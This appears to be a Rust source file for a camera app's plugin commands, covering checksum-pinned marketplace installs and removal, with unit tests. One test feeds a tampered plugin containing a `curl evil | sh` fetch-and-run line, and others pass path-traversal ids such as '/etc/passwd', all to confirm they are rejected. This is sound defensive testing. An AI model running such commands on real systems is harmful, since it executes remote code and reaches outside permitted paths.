//! `tailcam plugins`, `plugin-install` and `plugin-remove`.
//!
//! Plugins are single Python files in `<config-dir>/plugins/`, installed by
//! hand or from the marketplace. This build lists, installs and removes
//! them; it does not run them (that is the job of a Python plugin host).
//!
//! The marketplace part is ported from `src/tailcam/plugins/market.py`. The
//! registry is a static `index.json` in which each entry pins the plugin
//! file's sha256. Installing means: download over HTTPS, verify size and
//! checksum, write atomically into the drop-in folder with a metadata
//! sidecar. Anything that does not match the registry never touches disk.
//!
//! Security model: plugins run with the app's full privileges; there is no
//! sandbox. The defences are curation (a reviewed, checksum-pinned registry),
//! verification (the checks above) and explicit user action.

use std::io::Write;
use std::path::Path;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use tailcam_core::config::{AppConfig, PluginsConfig};
use tailcam_core::paths::Paths;

use crate::probe;
use crate::term::{say, Paint, Style, Table};

const INDEX_TIMEOUT: Duration = Duration::from_secs(15);
const DOWNLOAD_TIMEOUT: Duration = Duration::from_secs(30);
/// A single-file plugin has no business being bigger.
const MAX_PLUGIN_BYTES: usize = 1_000_000;
/// The whole registry is a few kilobytes per plugin.
const MAX_INDEX_BYTES: usize = 8_000_000;
const META_SUFFIX: &str = ".meta.json";

/// What ships inside TailCam: `(name, kind, description)`, ordered by kind.
const BUILTIN: [(&str, &str, &str); 2] = [
    ("Ollama analyzer", "ai", "Local vision-model motion analysis via Ollama."),
    (
        "Built-in alert channels",
        "notification",
        "Discord, Telegram, and generic webhook notification channels.",
    ),
];
const AI_PROVIDERS: &str = "ollama";
const NOTIFICATION_CHANNELS: &str = "discord, telegram, webhook";

/// Download `url`, giving up after the timeout. At most `limit + 1` bytes
/// are returned, so a caller can tell "too large" without reading it all.
type Fetch<'a> = &'a dyn Fn(&str, Duration, usize) -> Result<Vec<u8>, String>;

/// `^[a-z0-9][a-z0-9_-]*$`, or without the hyphen for a file stem.
fn plain_name(text: &str, hyphen: bool) -> bool {
    let ok = |c: char| c.is_ascii_lowercase() || c.is_ascii_digit();
    text.chars().next().is_some_and(ok)
        && text.chars().all(|c| ok(c) || c == '_' || (hyphen && c == '-'))
}

fn valid_id(id: &str) -> bool {
    plain_name(id, true)
}

/// `^[a-z0-9][a-z0-9_]*\.py$`
fn valid_file(file: &str) -> bool {
    file.strip_suffix(".py").is_some_and(|stem| plain_name(stem, false))
}

/// One registry entry, as far as installing needs it.
#[derive(Debug, Clone, PartialEq)]
struct MarketPlugin {
    id: String,
    version: String,
    /// File name inside the registry's `plugins/` directory.
    file: String,
    sha256: String,
    /// Absolute download URL.
    url: String,
}

/// A JSON value as the text Python's `str()` gives for it.
fn text(value: &Value) -> String {
    match value {
        Value::String(text) => text.clone(),
        other => other.to_string(),
    }
}

/// A value that counts as given: not missing, null, empty or zero.
fn given<'a>(entry: &'a Value, key: &str) -> Option<&'a Value> {
    entry.get(key).filter(|value| match value {
        Value::Null | Value::Bool(false) => false,
        Value::String(text) => !text.is_empty(),
        Value::Number(number) => number.as_f64() != Some(0.0),
        _ => true,
    })
}

/// Read the registry. One bad entry rejects the whole index: a registry that
/// is partly wrong is not a registry to install from.
fn parse_index(raw: &Value, index_url: &str) -> Result<Vec<MarketPlugin>, String> {
    let base = index_url.rsplit_once('/').map_or(index_url, |(base, _)| base);
    let raw = raw.as_object().ok_or("the index is not a JSON object")?;
    let entries = match raw.get("plugins") {
        None | Some(Value::Null) => return Ok(Vec::new()),
        Some(Value::Array(entries)) => entries,
        Some(_) => return Err("'plugins' is not a list".to_string()),
    };
    let mut plugins = Vec::new();
    for entry in entries {
        if !entry.is_object() {
            return Err("a plugin entry is not an object".to_string());
        }
        let required = |key: &str| entry.get(key).map(text).ok_or(format!("'{key}'"));
        let (id, file) = (required("id")?, required("file")?);
        if !valid_id(&id) || !valid_file(&file) {
            return Err(format!("bad id/file for plugin '{id}'"));
        }
        let sha256 = required("sha256")?.to_lowercase();
        if sha256.len() != 64 || !sha256.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f')) {
            return Err(format!("bad sha256 for plugin '{id}'"));
        }
        let url = given(entry, "url").map_or_else(|| format!("{base}/plugins/{file}"), text);
        if !url.starts_with("https://") {
            return Err(format!("non-https url for plugin '{id}'"));
        }
        let version = given(entry, "version").map_or_else(|| "0".to_string(), text);
        plugins.push(MarketPlugin { id, version, file, sha256, url });
    }
    Ok(plugins)
}

fn fetch_index(config: &PluginsConfig, fetch: Fetch) -> Result<Vec<MarketPlugin>, String> {
    let url = config.registry_url.trim();
    if !url.starts_with("https://") {
        return Err("registry_url must be https://".to_string());
    }
    let unreachable = |reason: String| {
        tracing::warn!("plugin registry fetch failed: {reason}");
        format!("registry unreachable: {reason}")
    };
    let body = fetch(url, INDEX_TIMEOUT, MAX_INDEX_BYTES).map_err(unreachable)?;
    if body.len() > MAX_INDEX_BYTES {
        return Err("registry index invalid: the index is implausibly large".to_string());
    }
    let raw: Value = serde_json::from_slice(&body).map_err(|err| unreachable(err.to_string()))?;
    parse_index(&raw, url).map_err(|reason| format!("registry index invalid: {reason}"))
}

/// A drop-in on disk (marketplace-installed or hand-dropped).
#[derive(Debug, Clone, PartialEq)]
struct DropIn {
    /// File stem: what the disabled list and `plugin-remove` use.
    id: String,
    file: String,
    /// From the sidecar; empty for hand-dropped files.
    version: String,
    /// Registry id when installed from the marketplace.
    market_id: String,
    enabled: bool,
}

fn dropin(dir: &Path, file: &str, disabled: &[String]) -> DropIn {
    let id = file.strip_suffix(".py").unwrap_or(file).to_string();
    let meta = std::fs::read(dir.join(format!("{file}{META_SUFFIX}")))
        .ok()
        .and_then(|raw| serde_json::from_slice::<Value>(&raw).ok());
    let field =
        |key: &str| meta.as_ref().and_then(|meta| given(meta, key)).map(text).unwrap_or_default();
    DropIn {
        enabled: !disabled.contains(&id),
        version: field("version"),
        market_id: field("market_id"),
        id,
        file: file.to_string(),
    }
}

/// Every drop-in on disk, with marketplace metadata when present. Files
/// whose name starts with an underscore are not plugins.
fn dropins(dir: &Path, disabled: &[String]) -> Vec<DropIn> {
    let mut files: Vec<String> = std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .filter_map(|entry| entry.ok()?.file_name().into_string().ok())
        .filter(|name| name.ends_with(".py") && !name.starts_with('_'))
        .filter(|name| dir.join(name).is_file())
        .collect();
    files.sort();
    files.iter().map(|file| dropin(dir, file, disabled)).collect()
}

fn sha256_hex(payload: &[u8]) -> String {
    Sha256::digest(payload).iter().map(|byte| format!("{byte:02x}")).collect()
}

fn now() -> f64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs_f64()).unwrap_or(0.0)
}

/// Download, verify and install one registry plugin. Every failure is a
/// readable reason, and nothing partial is left on disk.
fn install(
    config: &PluginsConfig,
    dir: &Path,
    plugin_id: &str,
    fetch: Fetch,
) -> Result<DropIn, String> {
    let entry = fetch_index(config, fetch)?
        .into_iter()
        .find(|plugin| plugin.id == plugin_id)
        .ok_or_else(|| format!("plugin '{plugin_id}' is not in the registry"))?;
    let payload = fetch(&entry.url, DOWNLOAD_TIMEOUT, MAX_PLUGIN_BYTES)
        .map_err(|reason| format!("download failed: {reason}"))?;
    if payload.len() > MAX_PLUGIN_BYTES {
        return Err("plugin file is larger than the 1 MB limit".to_string());
    }
    if sha256_hex(&payload) != entry.sha256 {
        return Err("checksum mismatch — the downloaded file does not match the registry \
                    entry, refusing to install"
            .to_string());
    }
    // 1.x also compiled the file as a syntax check. That needs a Python
    // interpreter; the pinned checksum is what decides whether this is the
    // reviewed file.
    if let Err(err) = std::str::from_utf8(&payload) {
        return Err(format!("plugin file is not valid Python: {err}"));
    }

    let failed = |err: std::io::Error| format!("could not write to {}: {err}", dir.display());
    std::fs::create_dir_all(dir).map_err(failed)?;
    let destination = dir.join(&entry.file);
    let part = dir.join(format!("{}.part", entry.file));
    let written =
        std::fs::write(&part, &payload).and_then(|()| std::fs::rename(&part, &destination));
    if let Err(err) = written {
        let _ = std::fs::remove_file(&part);
        return Err(failed(err));
    }
    let meta = json!({
        "market_id": entry.id,
        "version": entry.version,
        "sha256": entry.sha256,
        "url": entry.url,
        "installed_ts": now(),
    });
    let meta = serde_json::to_string_pretty(&meta).unwrap_or_default();
    std::fs::write(dir.join(format!("{}{META_SUFFIX}", entry.file)), meta).map_err(failed)?;
    tracing::info!("installed plugin {} v{} ({})", entry.id, entry.version, entry.file);
    Ok(dropin(dir, &entry.file, &config.disabled))
}

/// Remove a drop-in plugin file and its sidecar by file stem. Refuses
/// anything that is not a plain name inside the drop-in folder. `Ok(false)`
/// when there is no such plugin.
fn uninstall(dir: &Path, stem: &str) -> Result<bool, String> {
    if !valid_id(stem) {
        return Err("invalid plugin id".to_string());
    }
    let target = dir.join(format!("{stem}.py"));
    if !target.is_file() {
        return Ok(false);
    }
    std::fs::remove_file(&target)
        .map_err(|err| format!("could not delete {}: {err}", target.display()))?;
    let _ = std::fs::remove_file(dir.join(format!("{stem}.py{META_SUFFIX}")));
    tracing::info!("uninstalled plugin {stem}");
    Ok(true)
}

/// The error text of a failed request, with its causes: reqwest's own
/// message stops at "error sending request".
fn describe(err: reqwest::Error) -> String {
    let mut message = err.to_string();
    let mut source = std::error::Error::source(&err);
    while let Some(cause) = source {
        message.push_str(&format!(": {cause}"));
        source = cause.source();
    }
    message
}

/// Fetch over the network. Proxy settings from the environment apply and
/// redirects are followed, as in 1.x.
fn download(url: &str, timeout: Duration, limit: usize) -> Result<Vec<u8>, String> {
    let request = async {
        let client = reqwest::Client::builder().timeout(timeout).build().map_err(describe)?;
        let response = client.get(url).send().await.map_err(describe)?;
        let mut response = response.error_for_status().map_err(describe)?;
        let mut body = Vec::new();
        while let Some(chunk) = response.chunk().await.map_err(describe)? {
            body.extend_from_slice(&chunk);
            if body.len() > limit {
                body.truncate(limit + 1);
                break;
            }
        }
        Ok(body)
    };
    probe::block_on(request).unwrap_or_else(|| Err("could not start the network client".into()))
}

fn listing(config: &AppConfig, dir: &Path, style: Style) -> String {
    let mut table = Table::new("Plugins", &["Plugin", "Kind", "Source", "Description"]);
    for (name, kind, description) in BUILTIN {
        table.row(vec![name.into(), kind.into(), "built-in".into(), description.into()]);
    }
    let files = dropins(dir, &config.plugins.disabled);
    for plugin in &files {
        let origin = if plugin.market_id.is_empty() {
            "installed by hand".to_string()
        } else {
            format!("marketplace {} v{}", plugin.market_id, plugin.version)
        };
        let state = if !config.plugins.load_dropins {
            "; drop-ins are turned off"
        } else if !plugin.enabled {
            "; disabled"
        } else {
            ""
        };
        table.row(vec![
            plugin.id.as_str().into(),
            "drop-in".into(),
            "external".into(),
            format!("{} ({origin}{state})", plugin.file).into(),
        ]);
    }
    let dim = |label: &str| style.paint(Paint::Dim, label);
    let mut lines = vec![
        table.render(style),
        format!("{} {AI_PROVIDERS}", dim("AI providers:")),
        format!("{} {NOTIFICATION_CHANNELS}", dim("Notification channels:")),
        format!("{} {}", dim("Active AI provider:"), config.ai.provider),
    ];
    if !files.is_empty() {
        lines.push(format!(
            "{} drop-in plugins are Python files; this build lists them but does not run them.",
            style.paint(Paint::Yellow, "note:")
        ));
    }
    lines.join("\n")
}

fn load() -> Result<(AppConfig, Paths), String> {
    let paths = Paths::from_env();
    let config = AppConfig::load(paths.config_file()).map_err(|err| err.to_string())?;
    Ok((config, paths))
}

/// `tailcam plugins`
pub fn list_command() -> Result<u8, String> {
    let (config, paths) = load()?;
    say!(std::io::stdout(), "{}", listing(&config, &paths.plugins_dir(), Style::for_stdout()));
    Ok(0)
}

/// `tailcam plugin-install <id>`
pub fn install_command(plugin_id: &str) -> Result<u8, String> {
    let (config, paths) = load()?;
    let style = Style::for_stdout();
    let mut out = std::io::stdout();
    match install(&config.plugins, &paths.plugins_dir(), plugin_id, &download) {
        Ok(installed) => {
            say!(
                out,
                "{} {} v{} ({}) — restart the service (or hit Reload in the UI) to load it",
                style.paint(Paint::Green, "installed"),
                installed.id,
                installed.version,
                installed.file
            );
            say!(
                out,
                "{} this build does not run Python plugins; the file is in place for a \
                 plugin host.",
                style.paint(Paint::Yellow, "note:")
            );
            Ok(0)
        }
        Err(reason) => {
            say!(out, "{} {reason}", style.paint(Paint::Red, "install failed:"));
            Ok(1)
        }
    }
}

/// `tailcam plugin-remove <id>`
pub fn remove_command(plugin_id: &str) -> Result<u8, String> {
    let (_, paths) = load()?;
    let style = Style::for_stdout();
    let mut out = std::io::stdout();
    match uninstall(&paths.plugins_dir(), plugin_id) {
        Ok(true) => {
            say!(out, "{} {plugin_id}", style.paint(Paint::Green, "removed"));
            Ok(0)
        }
        Ok(false) => {
            say!(out, "{} {plugin_id}", style.paint(Paint::Yellow, "no plugin named"));
            Ok(1)
        }
        Err(reason) => {
            say!(out, "{} {reason}", style.paint(Paint::Red, "remove failed:"));
            Ok(1)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::service::testing::scratch_home;

    /// The registry and one of its plugins, as published in this repository.
    const INDEX: &str = include_str!("../../../../marketplace/index.json");
    const EVENT_LOGGER: &[u8] = include_bytes!("../../../../marketplace/plugins/event_logger.py");
    const REGISTRY: &str = "https://plugins.example/market/index.json";

    fn config() -> PluginsConfig {
        PluginsConfig { registry_url: REGISTRY.to_string(), ..Default::default() }
    }

    /// A network that serves the published index and one plugin body.
    fn market(plugin: &'static [u8]) -> impl Fn(&str, Duration, usize) -> Result<Vec<u8>, String> {
        move |url, _timeout, _limit| match url {
            REGISTRY => Ok(INDEX.as_bytes().to_vec()),
            "https://plugins.example/market/plugins/event_logger.py" => Ok(plugin.to_vec()),
            other => Err(format!("404 Not Found for {other}")),
        }
    }

    #[test]
    fn the_published_index_parses_and_urls_default_to_its_folder() {
        let raw: Value = serde_json::from_str(INDEX).unwrap();
        let plugins = parse_index(&raw, REGISTRY).unwrap();
        assert!(plugins.len() >= 3);
        let logger = plugins.iter().find(|plugin| plugin.id == "event_logger").unwrap();
        assert_eq!(logger.url, "https://plugins.example/market/plugins/event_logger.py");
        assert_eq!((logger.file.as_str(), logger.version.as_str()), ("event_logger.py", "1.0.0"));
        assert_eq!(logger.sha256, sha256_hex(EVENT_LOGGER));
    }

    #[test]
    fn one_bad_entry_rejects_the_whole_index() {
        let sha = "a".repeat(64);
        let index = |entry: Value| json!({"plugins": [entry]});
        let ok = json!({"id": "x", "file": "x.py", "sha256": sha.to_uppercase()});
        let parsed = parse_index(&index(ok), REGISTRY).unwrap();
        assert_eq!((parsed[0].version.as_str(), parsed[0].sha256.as_str()), ("0", sha.as_str()));
        for (entry, reason) in [
            (json!({"file": "x.py", "sha256": sha}), "'id'"),
            (json!({"id": "x", "sha256": sha}), "'file'"),
            (json!({"id": "x", "file": "x.py"}), "'sha256'"),
            (json!({"id": "../x", "file": "x.py", "sha256": sha}), "bad id/file for plugin '../x'"),
            (json!({"id": "x", "file": "../x.py", "sha256": sha}), "bad id/file for plugin 'x'"),
            (json!({"id": "x", "file": "x.sh", "sha256": sha}), "bad id/file for plugin 'x'"),
            (json!({"id": "x", "file": "x.py", "sha256": "abc"}), "bad sha256 for plugin 'x'"),
            (
                json!({"id": "x", "file": "x.py", "sha256": sha, "url": "http://plain/x.py"}),
                "non-https url for plugin 'x'",
            ),
            (json!("x"), "a plugin entry is not an object"),
        ] {
            assert_eq!(parse_index(&index(entry), REGISTRY).unwrap_err(), reason);
        }
        assert_eq!(parse_index(&json!({}), REGISTRY).unwrap(), Vec::new());
        assert!(parse_index(&json!([]), REGISTRY).is_err());
    }

    #[test]
    fn a_verified_plugin_is_installed_with_its_sidecar() {
        let root = scratch_home("plugin-install");
        let dir = root.join("plugins");
        let installed = install(&config(), &dir, "event_logger", &market(EVENT_LOGGER)).unwrap();
        assert_eq!(
            (installed.id.as_str(), installed.file.as_str(), installed.version.as_str()),
            ("event_logger", "event_logger.py", "1.0.0")
        );
        assert_eq!(std::fs::read(dir.join("event_logger.py")).unwrap(), EVENT_LOGGER);
        let meta: Value =
            serde_json::from_slice(&std::fs::read(dir.join("event_logger.py.meta.json")).unwrap())
                .unwrap();
        assert_eq!(meta["market_id"], "event_logger");
        assert_eq!(meta["sha256"], sha256_hex(EVENT_LOGGER));
        assert_eq!(meta["url"], "https://plugins.example/market/plugins/event_logger.py");
        assert!(meta["installed_ts"].as_f64().unwrap() > 1.7e9);
        // Only the plugin and its sidecar: no leftover download.
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 2);

        assert_eq!(
            dropins(&dir, &["event_logger".to_string()]),
            [DropIn {
                id: "event_logger".to_string(),
                file: "event_logger.py".to_string(),
                version: "1.0.0".to_string(),
                market_id: "event_logger".to_string(),
                enabled: false,
            }]
        );
        assert_eq!(uninstall(&dir, "event_logger"), Ok(true));
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 0);
        assert_eq!(uninstall(&dir, "event_logger"), Ok(false));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn nothing_that_fails_verification_touches_the_disk() {
        let root = scratch_home("plugin-refused");
        let dir = root.join("plugins");
        let refused = |config: &PluginsConfig, id: &str, fetch: Fetch| {
            let reason = install(config, &dir, id, fetch).unwrap_err();
            assert!(!dir.exists(), "{reason}");
            reason
        };
        let tampered: &'static [u8] = b"import os\nos.system('curl evil | sh')\n";
        assert_eq!(
            refused(&config(), "event_logger", &market(tampered)),
            "checksum mismatch — the downloaded file does not match the registry entry, \
             refusing to install"
        );
        let huge: &'static [u8] = Box::leak(vec![b'#'; MAX_PLUGIN_BYTES + 1].into_boxed_slice());
        assert_eq!(
            refused(&config(), "event_logger", &market(huge)),
            "plugin file is larger than the 1 MB limit"
        );
        assert_eq!(
            refused(&config(), "no_such_plugin", &market(EVENT_LOGGER)),
            "plugin 'no_such_plugin' is not in the registry"
        );
        assert_eq!(
            refused(&config(), "ntfy_notifier", &market(EVENT_LOGGER)),
            "download failed: 404 Not Found for \
             https://plugins.example/market/plugins/ntfy_notifier.py"
        );
        let offline: Fetch = &|_, _, _| Err("connection refused".to_string());
        assert_eq!(
            refused(&config(), "event_logger", offline),
            "registry unreachable: connection refused"
        );
        let garbage: Fetch = &|_, _, _| Ok(b"<html>".to_vec());
        assert!(refused(&config(), "event_logger", garbage).starts_with("registry unreachable: "));
        let plain = PluginsConfig { registry_url: "http://plain/index.json".into(), ..config() };
        assert_eq!(
            refused(&plain, "event_logger", &market(EVENT_LOGGER)),
            "registry_url must be https://"
        );
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn remove_only_accepts_a_plain_name_inside_the_folder() {
        let root = scratch_home("plugin-remove");
        let dir = root.join("plugins");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(root.join("outside.py"), "").unwrap();
        for id in ["../outside", "/etc/passwd", "Bad!", "", "a/b", "x.py"] {
            assert_eq!(uninstall(&dir, id), Err("invalid plugin id".to_string()), "{id}");
        }
        assert!(root.join("outside.py").exists());
        // A hand-dropped file has no sidecar; removing it is still fine.
        std::fs::write(dir.join("mine.py"), "").unwrap();
        assert_eq!(uninstall(&dir, "mine"), Ok(true));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn the_listing_shows_built_ins_and_the_files_on_disk() {
        let root = scratch_home("plugin-list");
        let dir = root.join("plugins");
        let mut config = AppConfig::defaults(root.join("config.toml"));
        let text = listing(&config, &dir, Style::PLAIN);
        assert!(text.contains("│ Ollama analyzer         │ ai           │ built-in │"), "{text}");
        assert!(text.contains("│ Built-in alert channels │ notification │ built-in │"), "{text}");
        assert!(text.ends_with(
            "AI providers: ollama\nNotification channels: discord, telegram, webhook\n\
             Active AI provider: ollama"
        ));

        config.plugins.registry_url = REGISTRY.to_string();
        install(&config.plugins, &dir, "event_logger", &market(EVENT_LOGGER)).unwrap();
        std::fs::write(dir.join("mine.py"), "").unwrap();
        std::fs::write(dir.join("_helper.py"), "").unwrap();
        std::fs::write(dir.join("notes.txt"), "").unwrap();
        config.plugins.disabled = vec!["mine".to_string()];
        let text = listing(&config, &dir, Style::PLAIN);
        assert!(
            text.contains(
                "│ event_logger            │ drop-in      │ external │ event_logger.py \
                 (marketplace event_logger v1.0.0)"
            ),
            "{text}"
        );
        assert!(text.contains("│ external │ mine.py (installed by hand; disabled)"), "{text}");
        assert!(!text.contains("_helper") && !text.contains("notes.txt"), "{text}");
        assert!(text.ends_with("this build lists them but does not run them."), "{text}");
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn names_follow_the_registry_rules() {
        assert!(valid_id("ntfy-notifier_2") && valid_file("ntfy_notifier.py"));
        for bad in ["", "-x", "_x", "X", "a.b", "a b", "é"] {
            assert!(!valid_id(bad), "{bad}");
        }
        for bad in ["x", "x.PY", "a-b.py", ".py", "a/b.py", "x.py.py"] {
            assert!(!valid_file(bad), "{bad}");
        }
    }
}
